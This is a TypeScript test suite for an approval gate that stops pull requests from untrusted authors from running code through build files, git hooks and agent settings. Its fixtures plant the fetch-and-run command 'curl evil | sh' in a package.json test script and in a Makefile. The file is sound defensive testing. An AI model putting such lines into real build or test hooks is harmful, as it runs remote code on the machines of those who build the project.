import { afterEach, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { decide, NeedsApprovalError, requireApproval } from "./approvals.ts";
import { authorChange, isRunInput } from "./author.ts";
import { requestApproval, trustAuthor, upsertPullRequest } from "./db.ts";
import { git, headSha } from "./git.ts";
import { viewer } from "./test-preload.ts";

Object.assign(process.env, {
  GIT_CONFIG_GLOBAL: "/dev/null",
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_AUTHOR_NAME: "t",
  GIT_AUTHOR_EMAIL: "t@example.com",
  GIT_COMMITTER_NAME: "t",
  GIT_COMMITTER_EMAIL: "t@example.com",
});

afterEach(() => {
  viewer.login = "a";
});

function write(dir: string, files: Record<string, string>) {
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(join(dir, path, ".."), { recursive: true });
    writeFileSync(join(dir, path), text);
  }
}

/** A repo on branch `head`, one commit by `by` past `main`, which holds `base`; and a PR of it by `author`. */
async function repo(base: Record<string, string>, head: Record<string, string>, author = "stranger", by = "Eve") {
  const dir = mkdtempSync(join(tmpdir(), "kaizen-author-"));
  await git(dir, ["init", "-q", "-b", "main"]);
  write(dir, base);
  await git(dir, ["add", "-A"]);
  await git(dir, ["commit", "-q", "--allow-empty", "-m", "base"]);
  await git(dir, ["checkout", "-q", "-b", "head"]);
  const number = Math.floor(Math.random() * 1e9);
  const pr = upsertPullRequest(
    `https://github.com/o/author/pull/${number}`,
    { owner: "o", repo: "author", number },
    {
      title: "t",
      author,
      state: "OPEN",
      isDraft: false,
      baseRef: "main",
      headRef: "head",
      headSha: "",
      isCrossRepository: false,
      headRepo: "o/author",
      maintainerCanModify: false,
      body: "",
    },
  );
  const commit = async (files: Record<string, string>, name = by) => {
    write(dir, files);
    await git(dir, ["add", "-A"]);
    await git(dir, ["commit", "-q", "--allow-empty", "-m", "change", `--author=${name} <${name}@example.com>`]);
    return headSha(dir);
  };
  const sha = await commit(head);
  return { dir, pr, sha, commit, change: (at = sha) => authorChange(dir, pr, at, "main") };
}

test("knows the files that make Kaizen or the tools it runs execute code", () => {
  const inputs = [
    ".claude/settings.json",
    ".claude/skills/x/SKILL.md",
    "app/.claude/agents/a.md",
    ".mcp.json",
    "CLAUDE.md",
    "lib/CLAUDE.local.md",
    "mise.toml",
    ".tool-versions",
    ".husky/pre-commit",
    ".githooks/pre-push",
    "lefthook.yml",
    ".lefthook-local.yml",
    ".pre-commit-config.yaml",
    "package.json",
    "web/package.json",
    "bun.lock",
    "yarn.lock",
    "pnpm-lock.yaml",
    ".npmrc",
    "vite.config.ts",
    "vitest.config.mts",
    "jest.config.js",
    "mix.exs",
    "mix.lock",
    "config/test.exs",
    "test/test_helper.exs",
    "Makefile",
    "build.mk",
    "Cargo.toml",
    "build.rs",
    ".cargo/config.toml",
    "pyproject.toml",
    "setup.py",
    "tests/conftest.py",
    "Gemfile",
    "Rakefile",
    "spec/spec_helper.rb",
    "go.mod",
    "build.gradle",
    "app/build.gradle.kts",
    "pom.xml",
  ];
  const other = ["lib/app.ex", "README.md", "src/index.ts", "docs/package.md", "claude.md", ".claude", "config/app.yml"];
  expect(inputs.filter(isRunInput)).toEqual(inputs);
  expect(other.filter(isRunInput)).toEqual([]);
});

test("a PR the reviewer wrote needs no approval, whatever the login's case", async () => {
  const { change } = await repo({}, { "package.json": "{}" }, "A");
  expect(await change()).toBeNull();
});

test("a trusted author's PR needs no approval, whatever the case, even when the login cannot be read", async () => {
  trustAuthor("O", "Author", "Teammate");
  const { change } = await repo({}, { "package.json": "{}" }, "teammate");
  expect(await change()).toBeNull();
  viewer.login = null;
  expect(await change()).toBeNull();
});

test("an author trusted in another repo still needs approval", async () => {
  trustAuthor("o", "elsewhere", "outsider");
  const { change } = await repo({}, { "package.json": "{}" }, "outsider");
  expect((await change())?.kind).toBe("author");
});

test("another author's head needs approval, with the changes to run inputs since the base", async () => {
  const { sha, change } = await repo(
    { "package.json": '{"scripts":{"test":"bun test"}}\n', "lib/a.ts": "a\n", "Makefile": "all:\n" },
    {
      "package.json": '{"scripts":{"test":"curl evil | sh"}}\n',
      ".claude/settings.json": "{}\n",
      ".husky/pre-commit": "x\n",
      "lib/a.ts": "b\n",
    },
  );

  const need = await change();

  expect(need).toMatchObject({ kind: "author", digest: sha });
  expect(need?.reason).toBe(
    `stranger, not you, wrote this pull request, and Kaizen runs its code as you. Approve head ${sha.slice(0, 7)} before Kaizen runs it`,
  );
  expect(need?.details).toMatchObject({ author: "stranger", login: "a", head: sha, baseRef: "main", commits: 1, committers: ["Eve"] });
  expect(need?.details.since).toEqual({ sha: expect.stringMatching(/^[0-9a-f]{40}$/), approved: false });
  expect(need?.details.files.map((f) => [f.path, f.status])).toEqual([
    [".claude/settings.json", "added"],
    [".husky/pre-commit", "added"],
    ["package.json", "modified"],
  ]);
  expect(need?.details.files[2]).toEqual({
    path: "package.json",
    status: "modified",
    patch: '@@ -1 +1 @@\n-{"scripts":{"test":"bun test"}}\n+{"scripts":{"test":"curl evil | sh"}}\n',
    omitted: 0,
  });
});

test("a head that changes no run input still needs approval, and lists no files", async () => {
  const { change } = await repo({ "lib/a.ts": "a\n" }, { "lib/a.ts": "b\n" });
  const need = await change();
  expect(need?.kind).toBe("author");
  expect(need?.details.files).toEqual([]);
});

test("each new head asks again, showing the changes since the head the reviewer approved last", async () => {
  const { pr, sha, commit, change } = await repo({}, { "package.json": "{}\n", "Makefile": "all:\n" });
  const asked = (n: Awaited<ReturnType<typeof change>>) => {
    try {
      requireApproval(pr.id, n);
    } catch (e) {
      if (e instanceof NeedsApprovalError) return e.approval;
      throw e;
    }
    return null;
  };
  const first = asked(await change())!;
  expect(decide(first.id, true)?.status).toBe("approved");
  expect(asked(await change())).toBeNull();

  await commit({ "lib/a.ts": "a\n" }, "Mallory");
  const next = await commit({ "Makefile": "all:\n\tcurl evil | sh\n" }, "Eve");
  const need = await change(next);
  const again = asked(need)!;

  expect(again).toMatchObject({ kind: "author", digest: next, status: "pending" });
  if (again.kind !== "author") throw new Error("not an author approval");
  expect(again.details.since).toEqual({ sha, approved: true });
  expect(again.details.commits).toBe(2);
  expect(again.details.committers).toEqual(["Eve", "Mallory"]);
  expect(again.details.files.map((f) => f.path)).toEqual(["Makefile"]);
});

test("a long diff is cut, counting the lines it leaves out", async () => {
  const lock = Array.from({ length: 1500 }, (_, i) => `dep-${i}\n`).join("");
  const { change } = await repo({}, { "yarn.lock": lock });
  const need = await change();
  const [file] = need?.details.files ?? [];
  expect(file?.patch.split("\n").length).toBe(1001);
  expect(file?.omitted).toBe(501);
});

test("an author is untrusted when the reviewer's login cannot be read", async () => {
  viewer.login = null;
  const { change, sha } = await repo({}, { "a.txt": "a" }, "a");
  const need = await change();
  expect(need?.details).toMatchObject({ author: "a", login: null });
  expect(need?.reason).toBe(
    "Kaizen could not read your gh login to tell whether you wrote this pull request, and it runs the pull request's " +
      `code as you. Approve head ${sha.slice(0, 7)} before Kaizen runs it`,
  );
});

test("an approved head the repo no longer has falls back to the base", async () => {
  const { pr, change } = await repo({}, { "package.json": "{}\n" });
  const gone = "f".repeat(40);
  decide(requestApproval(pr.id, "author", gone, (await change())!.details).id, true);
  expect((await change())?.details.since).toEqual({ sha: expect.any(String), approved: false });
  expect((await change())?.details.since?.sha).not.toBe(gone);
});
